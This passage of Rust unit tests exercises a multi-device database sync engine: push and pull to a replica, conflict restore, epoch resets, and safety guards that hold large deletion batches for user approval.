        scan_workspace_file_bodies(&conn_b, ws_id_b, &b_managed_dir).unwrap();
        let pushed_b = sync_push(&conn_b, target_id, transport.as_ref(), 100).unwrap();
        assert_eq!(pushed_b, 1, "Instance B must push updated MEMORY.md to replica");

        // Instance A pulls from transport
        let pulled_a = sync_pull(&conn_a, target_id, transport.as_ref(), 100).unwrap();
        assert_eq!(pulled_a, 1, "Instance A must pull updated MEMORY.md from replica");

        // Instance A's local disk file converges to B's edit!
        let memory_a_path = superconsole_a.join("MEMORY.md");
        assert_eq!(
            std::fs::read_to_string(&memory_a_path).unwrap(),
            "Updated memory edited on device B managed root",
            "Instance A's working copy must converge to Instance B's edits"
        );

        // Pull then push on A writes zero rows (loop guard)
        let push_after_pull_a = sync_push(&conn_a, target_id, transport.as_ref(), 100).unwrap();
        assert_eq!(push_after_pull_a, 0, "Pull then push on A must write zero rows (loop guard)");

        std::env::remove_var("SUPERCONSOLE_DATA_DIR");
    }

    #[test]
    fn test_device_sync_full_status_query() {
        let conn = setup_test_db();
        let target_id = "test-target-status";
        let device_id = "test-device-status";
        sync_enable(&conn, target_id, device_id).unwrap();

        // Update quota and budget state
        conn.execute(
            "UPDATE sync_state SET daily_write_count = 1250, daily_write_budget = 200000, \
                    mirror_size_bytes = 1048576, mirror_size_limit_bytes = 5368709120, \
                    last_sync_at = 1729000000000, last_push_at = 1729000000000 \
             WHERE target_id = ?1",
            params![target_id],
        )
        .unwrap();

        let status = get_device_sync_full_status(&conn, Some(target_id), true).unwrap();
        assert_eq!(status.target_id, target_id);
        assert_eq!(status.device_id, device_id);
        assert!(status.is_enabled);
        assert!(!status.is_paused);
        assert!(status.is_configured);
        assert_eq!(status.daily_write_count, 1250);
        assert_eq!(status.daily_write_budget, 200000);
        assert_eq!(status.mirror_size_bytes, 1048576);
        assert_eq!(status.mirror_size_limit_bytes, 5368709120);
        assert_eq!(status.mirror_status, MirrorStatus::Normal);
        assert_eq!(status.last_sync_at, Some(1729000000000));
        assert_eq!(status.last_push_at, Some(1729000000000));
    }

    #[test]
    fn test_toggle_sync_pause() {
        let conn = setup_test_db();
        let target_id = "test-target-pause";
        let device_id = "test-device-pause";
        sync_enable(&conn, target_id, device_id).unwrap();

        // Pause
        toggle_sync_pause(&conn, target_id, true).unwrap();
        let status = get_device_sync_full_status(&conn, Some(target_id), false).unwrap();
        assert!(status.is_paused);

        // Resume
        toggle_sync_pause(&conn, target_id, false).unwrap();
        let status_resumed = get_device_sync_full_status(&conn, Some(target_id), false).unwrap();
        assert!(!status_resumed.is_paused);
    }

    #[test]
    fn test_sync_conflicts_ui_query_and_restore() {
        let conn = setup_test_db();
        let target_id = "test-target-conf-ui";
        let device_id = "test-device-conf-ui";
        sync_enable(&conn, target_id, device_id).unwrap();

        let temp_dir = tempfile::tempdir().unwrap();
        let ws_path = temp_dir.path().to_str().unwrap();

        conn.execute(
            "INSERT INTO workspaces (name, path, root_kind) VALUES ('Conflict UI WS', ?1, 'linked')",
            params![ws_path],
        )
        .unwrap();
        let ws_id = conn.last_insert_rowid();

        let wiki_dir = temp_dir.path().join(".superconsole").join("wiki");
        std::fs::create_dir_all(&wiki_dir).unwrap();
        let doc_file = wiki_dir.join("guide.md");
        std::fs::write(&doc_file, "Winning local content").unwrap();

        // Insert a conflict record
        let conflict_id = "conf-ui-1";
        let row_key = format!("project:{}:wiki/guide.md", ws_id);
        conn.execute(
            "INSERT INTO sync_conflicts (id, target_id, table_name, row_key, winning_hlc, losing_hlc, losing_row, resolved, created_at) \
             VALUES (?1, ?2, 'file_bodies', ?3, '200:0:dev-a', '100:0:dev-b', 'Old losing content', 0, 1000)",
            params![conflict_id, target_id, row_key],
        )
        .unwrap();

        // Query list of conflicts
        let conflicts = list_sync_conflicts(&conn).unwrap();
        assert_eq!(conflicts.len(), 1);
        assert_eq!(conflicts[0].id, conflict_id);
        assert!(!conflicts[0].resolved);

        // Restore conflict
        restore_sync_conflict(&conn, conflict_id).unwrap();

        // Assert unresolved conflicts is now 0
        let remaining = list_sync_conflicts(&conn).unwrap();
        assert_eq!(remaining.len(), 0);

        // Assert file restored on disk
        assert_eq!(std::fs::read_to_string(&doc_file).unwrap(), "Old losing content");
    }

    #[test]
    fn test_reset_replica_database_drops_and_reprovisions() {
        let local = Connection::open_in_memory().unwrap();
        crate::db::schema::localdb::provision_local_database(&local).unwrap();
        provision_sync_bookkeeping(&local).unwrap();

        let replica = Connection::open_in_memory().unwrap();
        // Provision an old/corrupt replica table and unrelated user table
        replica
            .execute_batch(r#"
                CREATE TABLE workspaces (id TEXT);
                CREATE TABLE sync_changes (seq INTEGER);
                CREATE TABLE sync_meta (key TEXT);
                CREATE TABLE sync_devices (id TEXT);
                CREATE TABLE some_user_custom_table (id TEXT);
            "#)
            .unwrap();

        let transport = FakeTransport::new(replica);
        let target_id = "personal";

        // Call reset_replica_database
        reset_replica_database(&local, target_id, &transport).unwrap();

        // Verify:
        // 1. Re-provisioned workspaces table now has correct sync columns
        {
            let guard = transport.replica.lock().unwrap();
            let cols: Vec<String> = guard
                .prepare("PRAGMA table_info(workspaces)")
                .unwrap()
                .query_map([], |r| r.get(1))
                .unwrap()
                .filter_map(|r| r.ok())
                .collect();
            assert!(cols.contains(&"_sid".to_string()));
            assert!(cols.contains(&"_hlc".to_string()));
            assert!(cols.contains(&"_device".to_string()));
            assert!(cols.contains(&"name".to_string()));

            // 2. Unrelated custom table was NOT dropped
            let custom_exists: bool = guard
                .query_row(
                    "SELECT 1 FROM sqlite_master WHERE type = 'table' AND name = 'some_user_custom_table'",
                    [],
                    |_| Ok(true),
                )
                .unwrap_or(false);
            assert!(custom_exists, "Unrelated tables must not be touched by sync reset!");
        }

        // 3. Schema validation against re-provisioned replica passes
        assert!(transport.validate_schema_shape(&local).is_ok());
    }

    #[test]
    fn test_no_mirror_prefix_in_generated_replica_ddl() {
        let conn = Connection::open_in_memory().unwrap();
        crate::db::schema::localdb::provision_local_database(&conn).unwrap();
        let ddl = generate_replica_ddl(&conn).unwrap();
        assert!(!ddl.is_empty(), "Generated replica DDL must not be empty");
        for stmt in &ddl {
            assert!(
                !stmt.contains("mirror_"),
                "Generated replica DDL statement must not contain 'mirror_':\n{stmt}"
            );
        }
    }

    #[test]
    fn test_deletion_safety_unmounted_or_moved_root_deletes_nothing() {
        let conn = setup_test_db();
        let temp_dir = tempfile::tempdir().unwrap();
        let ws_path = temp_dir.path();
        let sc_dir = ws_path.join(".superconsole");
        std::fs::create_dir_all(&sc_dir).unwrap();

        for i in 1..=5 {
            std::fs::write(sc_dir.join(format!("file_{i}.txt")), format!("content {i}")).unwrap();
        }

        let ws_id = 42;
        conn.execute(
            "INSERT INTO workspaces (id, name, path) VALUES (?1, 'Test WS', ?2)",
            params![ws_id, ws_path.to_string_lossy().to_string()],
        ).unwrap();

        // Initial scan
        let res1 = scan_workspace_file_bodies(&conn, ws_id, ws_path).unwrap();
        assert_eq!(res1.files_upserted, 5);
        assert_eq!(res1.files_deleted, 0);

        let rows_count: i64 = conn
            .query_row("SELECT count(*) FROM file_bodies WHERE scope = 'project' AND scope_id = '42'", [], |r| r.get(0))
            .unwrap();
        assert_eq!(rows_count, 5);

        // 1. Unmounted root test: point to non-existent directory
        let unmounted = ws_path.join("unmounted_mountpoint_404");
        let res_unmounted = scan_workspace_file_bodies(&conn, ws_id, &unmounted).unwrap();
        assert_eq!(res_unmounted.files_deleted, 0);
        let rows_after_unmounted: i64 = conn
            .query_row("SELECT count(*) FROM file_bodies WHERE scope = 'project' AND scope_id = '42'", [], |r| r.get(0))
            .unwrap();
        assert_eq!(rows_after_unmounted, 5, "Unmounted root must never delete file_bodies rows");

        // 2. Moved root test: workspace root exists, but .superconsole/ is missing
        let moved_sc = ws_path.join(".superconsole_renamed");
        std::fs::rename(&sc_dir, &moved_sc).unwrap();
        let res_moved = scan_workspace_file_bodies(&conn, ws_id, ws_path).unwrap();
        assert_eq!(res_moved.files_deleted, 0);
        let rows_after_moved: i64 = conn
            .query_row("SELECT count(*) FROM file_bodies WHERE scope = 'project' AND scope_id = '42'", [], |r| r.get(0))
            .unwrap();
        assert_eq!(rows_after_moved, 5, "Moved/missing .superconsole must never delete file_bodies rows");
    }

    #[test]
    fn test_deletion_safety_scan_over_threshold_creates_inbox_item_and_deletes_nothing() {
        let conn = setup_test_db();
        let temp_dir = tempfile::tempdir().unwrap();
        let ws_path = temp_dir.path();
        let sc_dir = ws_path.join(".superconsole");
        std::fs::create_dir_all(&sc_dir).unwrap();

        for i in 1..=25 {
            std::fs::write(sc_dir.join(format!("doc_{i}.txt")), format!("content {i}")).unwrap();
        }

        let ws_id = 99;
        conn.execute(
            "INSERT INTO workspaces (id, name, path) VALUES (?1, 'Big WS', ?2)",
            params![ws_id, ws_path.to_string_lossy().to_string()],
        ).unwrap();

        scan_workspace_file_bodies(&conn, ws_id, ws_path).unwrap();
        let initial_rows: i64 = conn
            .query_row("SELECT count(*) FROM file_bodies WHERE scope = 'project' AND scope_id = '99'", [], |r| r.get(0))
            .unwrap();
        assert_eq!(initial_rows, 25);

        // Delete 21 files on disk (would delete >20 files and 21/25 = 84% > 25%)
        for i in 1..=21 {
            std::fs::remove_file(sc_dir.join(format!("doc_{i}.txt"))).unwrap();
        }

        // Scan again -> should trigger deletion safety guard
        let res = scan_workspace_file_bodies(&conn, ws_id, ws_path).unwrap();
        assert_eq!(res.files_deleted, 0, "Safety guard must prevent deleting rows when over threshold");

        let rows_after: i64 = conn
            .query_row("SELECT count(*) FROM file_bodies WHERE scope = 'project' AND scope_id = '99'", [], |r| r.get(0))
            .unwrap();
        assert_eq!(rows_after, 25, "All 25 rows must be retained");

        // Inbox item must be raised
        let inbox_count: i64 = conn
            .query_row(
                "SELECT count(*) FROM inbox WHERE workspace_id = 99 AND title = 'Deletion Safety Guard Triggered'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(inbox_count, 1, "Must raise an inbox item when deletion safety guard triggers");

        // Repeated scans must NOT duplicate the inbox item
        scan_workspace_file_bodies(&conn, ws_id, ws_path).unwrap();
        let inbox_count_2: i64 = conn
            .query_row(
                "SELECT count(*) FROM inbox WHERE workspace_id = 99 AND title = 'Deletion Safety Guard Triggered'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(inbox_count_2, 1, "Repeated scans must not create duplicate inbox items");

        let bot_approvals_count: i64 = conn
            .query_row("SELECT count(*) FROM bot_approvals", [], |r| r.get(0))
            .unwrap();
        assert_eq!(bot_approvals_count, 0, "Deletion safety must not write to bot_approvals");
    }

    #[test]
    fn test_deletion_safety_normal_delete_moves_to_sync_trash() {
        let conn = setup_test_db();
        let temp_dir = tempfile::tempdir().unwrap();
        let ws_path = temp_dir.path();
        let sc_dir = ws_path.join(".superconsole");
        std::fs::create_dir_all(&sc_dir).unwrap();

        let file_path = sc_dir.join("normal_note.md");
        std::fs::write(&file_path, "normal content").unwrap();

        let ws_id = 55;
        conn.execute(
            "INSERT INTO workspaces (id, name, path) VALUES (?1, 'Normal WS', ?2)",
            params![ws_id, ws_path.to_string_lossy().to_string()],
        ).unwrap();

        // Scan creates row
        scan_workspace_file_bodies(&conn, ws_id, ws_path).unwrap();
        assert!(file_path.exists());

        // Simulate remote delete of this file
        let delete_row = MirrorRow {
            sid: "project:55:normal_note.md:0".to_string(),
            hlc: "1000:0:other_device".to_string(),
            device_id: "other_device".to_string(),
            deleted: true,
            data: serde_json::Map::new(),
        };

        apply_remote_row(&conn, "file_bodies", &delete_row, "local_device").unwrap();

        // 1. Original file is gone
        assert!(!file_path.exists(), "Original file must be removed from working location");

        // 2. File was moved to .superconsole/.sync-trash/<YYYY-MM-DD>/normal_note.md
        let date_folder = chrono::Utc::now().format("%Y-%m-%d").to_string();
        let trash_file = sc_dir.join(".sync-trash").join(date_folder).join("normal_note.md");
        assert!(trash_file.exists(), "Deleted file must be moved to .sync-trash folder");
        let content = std::fs::read_to_string(&trash_file).unwrap();
        assert_eq!(content, "normal content");

        // 3. Rescan ignores .sync-trash
        let res = scan_workspace_file_bodies(&conn, ws_id, ws_path).unwrap();
        assert_eq!(res.files_scanned, 0, ".sync-trash must never be scanned as workspace files");
    }

    #[test]
    fn test_no_userdb_row_receives_platform_data_and_sync_engine_stays_off() {
        let conn = Connection::open_in_memory().unwrap();
        crate::db::schema::localdb::provision_local_database(&conn).unwrap();
        let db = crate::db::Db(Mutex::new(conn));

        // 1. Verify userdb table has no rows
        {
            let conn = db.0.lock().unwrap();
            let count: i64 = conn.query_row("SELECT count(*) FROM userdb", [], |r| r.get(0)).unwrap_or(0);
            assert_eq!(count, 0, "Initial state has no userdb rows");
        }

        // 2. resolve_userdb_config returns None
        assert!(crate::userdb::resolve_userdb_config(&db).is_none());

        // 3. Simulate sign-in receiving platform-owned data (P & C tables from centraldb)
        let cloud_payload = serde_json::json!({
            "user": {
                "id": "usr_platform_123",
                "email": "user@example.com",
                "first_name": "Test",
                "last_name": "User",
                "off_platform": 0
            },
            "orgs": [
                {
                    "id": "org_platform_abc",
                    "name": "Platform Org"
                }
            ]
        }).to_string();

        db.set_cloud_identity(&cloud_payload).unwrap();

        // 4. Verify platform-owned data (organizations) was received and stored in SQLite
        let orgs = db.list_organizations().unwrap();
        assert!(orgs.iter().any(|o| o.name == "Platform Org" && o.org_id.as_deref() == Some("org_platform_abc")));

        // 5. Verify sync engine is completely off:
        // Triggering device sync without userdb credentials does not push or pull
        let userdb_cfg = crate::userdb::resolve_userdb_config(&db);
        assert!(userdb_cfg.is_none());

        let conn = db.0.lock().unwrap();
        let sync_status = trigger_device_sync_now(&conn, "personal", userdb_cfg).unwrap();
        assert!(!sync_status.is_configured);

        // 6. Zero outbox rows written by triggers
        let outbox_count: i64 = conn.query_row("SELECT count(*) FROM sync_outbox", [], |r| r.get(0)).unwrap_or(0);
        assert_eq!(outbox_count, 0, "Sync engine must stay off with zero outbox writes");
    }

    #[test]
    #[ignore]
    fn test_hrana_transport_real_turso_integration() {
        let url = match std::env::var("TURSO_TEST_URL") {
            Ok(u) if !u.trim().is_empty() => u,
            _ => return,
        };
        let token = match std::env::var("TURSO_TEST_TOKEN") {
            Ok(t) if !t.trim().is_empty() => t,
            _ => return,
        };

        // reqwest::blocking::Client internally creates its own Tokio runtime.
        // Dropping it inside an async context panics with "Cannot drop a runtime
        // in a context where blocking is not allowed". Run the whole test body on
        // a plain OS thread (matching the production spawn_blocking path).
        std::thread::spawn(move || {
            let transport = HranaTransport::new(url, token);

            let local_a = Connection::open_in_memory().unwrap();
            crate::db::schema::localdb::provision_local_database(&local_a).unwrap();
            let target_id = "personal"; // must match trigger target_id baked by provision_local_database
            let dev_a = "device_test_alpha";
            let dev_b = "device_test_beta";

            // sync_enable = sync_init + enabled=1 + install_triggers + backfill_outbox
            // Using sync_enable is required: triggers are baked at install time with target_id,
            // so using sync_init (which doesn't install triggers) means no outbox rows ever fire.
            sync_enable(&local_a, target_id, dev_a).unwrap();

            // 1. Device A pushes an insert
            local_a.execute("INSERT INTO workspaces (id, name, path) VALUES (1, 'RealTursoWS', '/tmp/rt')", []).unwrap();
            let pushed_ins = sync_push(&local_a, target_id, &transport, 10).unwrap();
            assert!(pushed_ins > 0, "Device A must push at least 1 outbox row, got 0. Check triggers are installed for target_id='{target_id}'.");

            // 2. Device B pulls Device A's insert
            let local_b = Connection::open_in_memory().unwrap();
            crate::db::schema::localdb::provision_local_database(&local_b).unwrap();
            sync_enable(&local_b, target_id, dev_b).unwrap();

            let pulled_b = sync_pull(&local_b, target_id, &transport, 10).unwrap();
            assert!(pulled_b > 0);
            let ws_name_b: String = local_b.query_row("SELECT name FROM workspaces LIMIT 1", [], |r| r.get(0)).unwrap();
            assert_eq!(ws_name_b, "RealTursoWS");

            // 3. Device A pushes a tombstone (deletion)
            local_a.execute("DELETE FROM workspaces WHERE id = 1", []).unwrap();
            let pushed_del = sync_push(&local_a, target_id, &transport, 10).unwrap();
            assert!(pushed_del > 0);

            // 4. Device B pulls the tombstone
            let pulled_del_b = sync_pull(&local_b, target_id, &transport, 10).unwrap();
            assert!(pulled_del_b > 0);
            let ws_count_b: i64 = local_b.query_row("SELECT count(*) FROM workspaces", [], |r| r.get(0)).unwrap();
            assert_eq!(ws_count_b, 0, "Device B must have applied tombstone deletion");
        })
        .join()
        .unwrap();
    }

    #[test]
    fn test_two_devices_epoch_reset_convergence() {
        let conn_a = setup_test_db();
        let conn_b = setup_test_db();
        let replica_conn = Connection::open_in_memory().unwrap();

        let initial_epoch = ulid::Ulid::new().to_string();
        let ddl = generate_replica_ddl_with_epoch(&conn_a, &initial_epoch).unwrap();
        for stmt in ddl {
            replica_conn.execute(&stmt, []).unwrap();
        }

        let transport = Arc::new(FakeTransport::new(replica_conn));
        let target_id = "test-epoch-reset-conv";

        sync_enable(&conn_a, target_id, "device_a").unwrap();
        sync_enable(&conn_b, target_id, "device_b").unwrap();

        // 1. Device A creates a workspace and pushes
        conn_a.execute(
            "INSERT INTO workspaces (id, name, path) VALUES (1, 'Workspace A', '/tmp/a')",
            [],
        )
        .unwrap();
        let pushed_a = sync_push(&conn_a, target_id, transport.as_ref(), 10).unwrap();
        assert_eq!(pushed_a, 1);

        // Device B pulls Workspace A
        let pulled_b = sync_pull(&conn_b, target_id, transport.as_ref(), 10).unwrap();
        assert_eq!(pulled_b, 1);

        // 2. Device B creates a workspace and pushes
        conn_b.execute(
            "INSERT INTO workspaces (id, name, path) VALUES (2, 'Workspace B', '/tmp/b')",
            [],
        )
        .unwrap();
        let pushed_b = sync_push(&conn_b, target_id, transport.as_ref(), 10).unwrap();
        assert_eq!(pushed_b, 1);

        // Device A pulls Workspace B
        let pulled_a = sync_pull(&conn_a, target_id, transport.as_ref(), 10).unwrap();
        assert_eq!(pulled_a, 1);

        // Both devices are currently synchronized and have 2 workspaces
        let count_a: i64 = conn_a.query_row("SELECT count(*) FROM workspaces", [], |r| r.get(0)).unwrap();
        let count_b: i64 = conn_b.query_row("SELECT count(*) FROM workspaces", [], |r| r.get(0)).unwrap();
        assert_eq!(count_a, 2);
        assert_eq!(count_b, 2);

        // Both devices have recorded initial_epoch
        let epoch_a: Option<String> = conn_a.query_row("SELECT epoch FROM sync_state WHERE target_id = ?1", params![target_id], |r| r.get(0)).unwrap();
        let epoch_b: Option<String> = conn_b.query_row("SELECT epoch FROM sync_state WHERE target_id = ?1", params![target_id], |r| r.get(0)).unwrap();
        assert_eq!(epoch_a.as_deref(), Some(initial_epoch.as_str()));
        assert_eq!(epoch_b.as_deref(), Some(initial_epoch.as_str()));

        // 3. Device A calls reset_replica_database
        reset_replica_database(&conn_a, target_id, transport.as_ref()).unwrap();

        // Replica now has a new epoch
        let new_epoch = transport.fetch_epoch().unwrap().unwrap();
        assert_ne!(new_epoch, initial_epoch);

        // Device A's sync_state has new epoch and outbox re-backfilled with fresh UUIDs.
        // Device A had 2 workspaces before reset (its own + pulled from Device B),
        // so re-backfill correctly produces 2 unpushed rows.
        let a_unpushed: i64 = conn_a.query_row("SELECT count(*) FROM sync_outbox WHERE target_id = ?1 AND pushed = 0", params![target_id], |r| r.get(0)).unwrap();
        assert_eq!(a_unpushed, 2);

        // Device A pushes all its data to the fresh replica
        let repushed_a = sync_push(&conn_a, target_id, transport.as_ref(), 10).unwrap();
        assert_eq!(repushed_a, 2);

        // 4. Device B calls sync_pull
        // Device B detects the epoch change, resets last_pulled_seq to 0, sets sync_phase_message,
        // and resets its outbox rows to pushed = 0
        let resynced_pull = sync_pull(&conn_b, target_id, transport.as_ref(), 10).unwrap();
        assert!(resynced_pull > 0);

        // Device B's epoch updated to new_epoch
        let epoch_b_after: Option<String> = conn_b.query_row("SELECT epoch FROM sync_state WHERE target_id = ?1", params![target_id], |r| r.get(0)).unwrap();
        assert_eq!(epoch_b_after.as_deref(), Some(new_epoch.as_str()));

        // Device B pushes its rows to the replica
        let b_unpushed: i64 = conn_b.query_row("SELECT count(*) FROM sync_outbox WHERE target_id = ?1 AND pushed = 0", params![target_id], |r| r.get(0)).unwrap();
        assert!(b_unpushed > 0);

        let repushed_b = sync_push(&conn_b, target_id, transport.as_ref(), 10).unwrap();
        assert!(repushed_b > 0);

        // After all rows pushed on B, sync_phase_message is cleared
        let phase_msg_b: Option<String> = conn_b.query_row("SELECT sync_phase_message FROM sync_state WHERE target_id = ?1", params![target_id], |r| r.get(0)).unwrap();
        assert_eq!(phase_msg_b, None);

        // Device A pulls B's rows
        let _ = sync_pull(&conn_a, target_id, transport.as_ref(), 10).unwrap();

        // 5. Final assertion: both devices converge without data loss
        let final_count_a: i64 = conn_a.query_row("SELECT count(*) FROM workspaces", [], |r| r.get(0)).unwrap();
        let final_count_b: i64 = conn_b.query_row("SELECT count(*) FROM workspaces", [], |r| r.get(0)).unwrap();
        assert_eq!(final_count_a, 2, "Device A must retain both workspaces");
        assert_eq!(final_count_b, 2, "Device B must retain both workspaces");

        let outbox_a_left: i64 = conn_a.query_row("SELECT count(*) FROM sync_outbox WHERE target_id = ?1 AND pushed = 0", params![target_id], |r| r.get(0)).unwrap();
        let outbox_b_left: i64 = conn_b.query_row("SELECT count(*) FROM sync_outbox WHERE target_id = ?1 AND pushed = 0", params![target_id], |r| r.get(0)).unwrap();
        assert_eq!(outbox_a_left, 0);
        assert_eq!(outbox_b_left, 0);
    }

    #[test]
    fn test_deletion_safety_apply_and_keep_scan_and_pull() {
        let conn = setup_test_db();
        let temp_dir = tempfile::tempdir().unwrap();
        let ws_path = temp_dir.path();
        let sc_dir = ws_path.join(".superconsole");
        std::fs::create_dir_all(&sc_dir).unwrap();

        for i in 1..=25 {
            std::fs::write(sc_dir.join(format!("doc_{i}.txt")), format!("content {i}")).unwrap();
        }

        let ws_id = 99;
        conn.execute(
            "INSERT INTO workspaces (id, name, path) VALUES (?1, 'Big WS', ?2)",
            params![ws_id, ws_path.to_string_lossy().to_string()],
        ).unwrap();

        // 1. Initial scan
        scan_workspace_file_bodies(&conn, ws_id, ws_path).unwrap();
        let initial_rows: i64 = conn
            .query_row("SELECT count(*) FROM file_bodies WHERE scope = 'project' AND scope_id = '99'", [], |r| r.get(0))
            .unwrap();
        assert_eq!(initial_rows, 25);

        // Delete 21 files on disk
        for i in 1..=21 {
            std::fs::remove_file(sc_dir.join(format!("doc_{i}.txt"))).unwrap();
        }

        // Scan again: safety triggers
        let res = scan_workspace_file_bodies(&conn, ws_id, ws_path).unwrap();
        assert_eq!(res.files_deleted, 0);

        let (approval_id, inbox_id): (String, i64) = conn
            .query_row(
                "SELECT approval_id, id FROM inbox WHERE workspace_id = 99 AND title = 'Deletion Safety Guard Triggered' AND status = 'unread'",
                [],
                |r| Ok((r.get(0)?, r.get(1)?)),
            )
            .unwrap();

        // Verify bot_approvals has zero rows for deletion safety
        let bot_app_count: i64 = conn
            .query_row("SELECT count(*) FROM bot_approvals", [], |r| r.get(0))
            .unwrap();
        assert_eq!(bot_app_count, 0, "Deletion safety must NEVER be stored in bot_approvals");

        // Verify inbox is not captured in sync_outbox
        let inbox_outbox_count: i64 = conn
            .query_row(
                "SELECT count(*) FROM sync_outbox WHERE table_name = 'inbox'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(
            inbox_outbox_count, 0,
            "Deletion safety inbox item must never be written to sync_outbox"
        );

        // Simulate user clicking item in InboxView (which marks status = 'read')
        conn.execute("UPDATE inbox SET status = 'read' WHERE id = ?1", params![inbox_id]).unwrap();

        // Test Apply deletions for Scan safety (even when status is 'read')
        apply_blocked_deletions(&conn, &approval_id, None).unwrap();

        let remaining_rows: i64 = conn
            .query_row(
                "SELECT count(*) FROM file_bodies WHERE scope = 'project' AND scope_id = '99'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(
            remaining_rows, 4,
            "Blocked deletions should now be applied (21 deleted, 4 remain)"
        );

        let inb_status: String = conn
            .query_row(
                "SELECT status FROM inbox WHERE id = ?1",
                params![inbox_id],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(inb_status, "approved");

        // bot_approvals still empty
        let bot_app_count_after: i64 = conn
            .query_row("SELECT count(*) FROM bot_approvals", [], |r| r.get(0))
            .unwrap();
        assert_eq!(bot_app_count_after, 0);

        // Test Keep files for Scan safety:
        let temp_dir_keep = tempfile::tempdir().unwrap();
        let ws_path_keep = temp_dir_keep.path();
        let sc_dir_keep = ws_path_keep.join(".superconsole");
        std::fs::create_dir_all(&sc_dir_keep).unwrap();
        for i in 1..=25 {
            std::fs::write(
                sc_dir_keep.join(format!("keep_{i}.txt")),
                format!("content {i}"),
            )
            .unwrap();
        }
        let ws_id_keep = 100;
        conn.execute(
            "INSERT INTO workspaces (id, name, path) VALUES (?1, 'Keep WS', ?2)",
            params![ws_id_keep, ws_path_keep.to_string_lossy().to_string()],
        )
        .unwrap();
        scan_workspace_file_bodies(&conn, ws_id_keep, ws_path_keep).unwrap();

        for i in 1..=21 {
            std::fs::remove_file(sc_dir_keep.join(format!("keep_{i}.txt"))).unwrap();
        }
        scan_workspace_file_bodies(&conn, ws_id_keep, ws_path_keep).unwrap();

        let approval_id_keep: String = conn
            .query_row(
                "SELECT approval_id FROM inbox WHERE workspace_id = 100 AND title = 'Deletion Safety Guard Triggered' AND status = 'unread'",
                [],
                |r| r.get(0),
            )
            .unwrap();

        // Simulate user clicking item in InboxView (which marks status = 'read')
        conn.execute("UPDATE inbox SET status = 'read' WHERE approval_id = ?1", params![approval_id_keep]).unwrap();

        keep_blocked_files(&conn, &approval_id_keep, None).unwrap();

        let kept_rows: i64 = conn
            .query_row(
                "SELECT count(*) FROM file_bodies WHERE scope = 'project' AND scope_id = '100'",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(
            kept_rows, 25,
            "Files should be kept in database when Keep is selected"
        );

        // Verify files were also restored to disk
        for i in 1..=21 {
            assert!(sc_dir_keep.join(format!("keep_{i}.txt")).exists(), "Keep files must restore missing file to disk");
        }

        let inb_status_keep: String = conn
            .query_row(
                "SELECT status FROM inbox WHERE approval_id = ?1",
                params![approval_id_keep],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(inb_status_keep, "rejected");

        // Subsequent scan should find all files present and NOT trigger safety guard
        let res_keep_scan = scan_workspace_file_bodies(&conn, ws_id_keep, ws_path_keep).unwrap();
        assert_eq!(res_keep_scan.files_deleted, 0);
        let inbox_keep_unresolved: i64 = conn
            .query_row(
                "SELECT count(*) FROM inbox WHERE workspace_id = 100 AND title = 'Deletion Safety Guard Triggered' AND status NOT IN ('approved', 'rejected')",
                [],
                |r| r.get(0),
            )
            .unwrap();
        assert_eq!(inbox_keep_unresolved, 0, "No new deletion safety inbox items should be created");

        // 2. Test Pull Safety and cursor behavior
        let conn_pull = setup_test_db();
        let replica_conn = Connection::open_in_memory().unwrap();
        provision_replica(&replica_conn, &conn_pull).unwrap();
        let transport = FakeTransport::new(replica_conn);
        let target_id = "test-pull-safety";
        sync_enable(&conn_pull, target_id, "pull_dev").unwrap();

        // Insert workspace locally and in replica
        conn_pull.execute("INSERT INTO workspaces (id, name, path) VALUES (1, 'Pull WS', '/tmp/pull_ws')", []).unwrap();
        {
            let rep = transport.replica.lock().unwrap();
            rep.execute("INSERT INTO workspaces (_sid, _hlc, _device, id, name, path) VALUES ('1', '1000:0:d1', 'd1', 1, 'Pull WS', '/tmp/pull_ws')", []).unwrap();
        }

        // On replica: insert 22 file_bodies marked deleted
        // and register changes in sync_changes at seq 1..=22
        {
            let rep = transport.replica.lock().unwrap();
            for i in 1..=22 {
                let sid = format!("project:1:file_{i}.txt:0");
                rep.execute(
                    "INSERT INTO file_bodies (_sid, _hlc, _device, _deleted, scope, scope_id, rel_path, chunk) \
                     VALUES (?1, '1000:0:other', 'other', 1, 'project', '1', ?2, 0)",
                    params![sid, format!("file_{i}.txt")],
                ).unwrap();
                rep.execute(
                    "INSERT INTO sync_changes (seq, table_name, row_key, hlc, device_id, op, created_at) \
                     VALUES (?1, 'file_bodies', ?2, '1000:0:other', 'other', 'delete', 1000000)",
                    params![i as i64, sid],
                ).unwrap();
            }
        }

        // Local pull: 22 remote file deletes > 20 threshold
        let pull_res = sync_pull(&conn_pull, target_id, &transport, 50).unwrap();
        assert_eq!(pull_res, 0, "No rows applied when pull is blocked by safety guard");

        // Assert cursor did NOT advance!
        let last_seq: i64 = conn_pull.query_row("SELECT last_pulled_seq FROM sync_state WHERE target_id = ?1", params![target_id], |r| r.get(0)).unwrap();
        assert_eq!(last_seq, 0, "Pull cursor must NOT advance past blocked deletion batch");

        // Check approval created in inbox only, NOT in bot_approvals
        let pull_approval_id: String = conn_pull
            .query_row(
                "SELECT approval_id FROM inbox WHERE title = 'Deletion Safety Guard Triggered' AND status = 'unread'",
                [],
                |r| r.get(0),
            )
            .unwrap();

        let pull_bot_approvals_count: i64 = conn_pull
            .query_row("SELECT count(*) FROM bot_approvals", [], |r| r.get(0))
            .unwrap();
        assert_eq!(pull_bot_approvals_count, 0, "Pull deletion safety must NEVER be written to bot_approvals");

        // Apply blocked deletions
        apply_blocked_deletions(&conn_pull, &pull_approval_id, None).unwrap();

        // Assert cursor advanced to max_seq (22)
        let last_seq_after: i64 = conn_pull.query_row("SELECT last_pulled_seq FROM sync_state WHERE target_id = ?1", params![target_id], |r| r.get(0)).unwrap();
        assert_eq!(last_seq_after, 22, "Pull cursor must advance to max blocked seq after approval");

        let inb_pull_status: String = conn_pull
            .query_row("SELECT status FROM inbox WHERE approval_id = ?1", params![pull_approval_id], |r| r.get(0))
            .unwrap();
        assert_eq!(inb_pull_status, "approved");
    }

    #[test]
    fn test_two_devices_save_same_session_log_converge_to_one_row() {
        let conn_a = setup_test_db();
        let conn_b = setup_test_db();
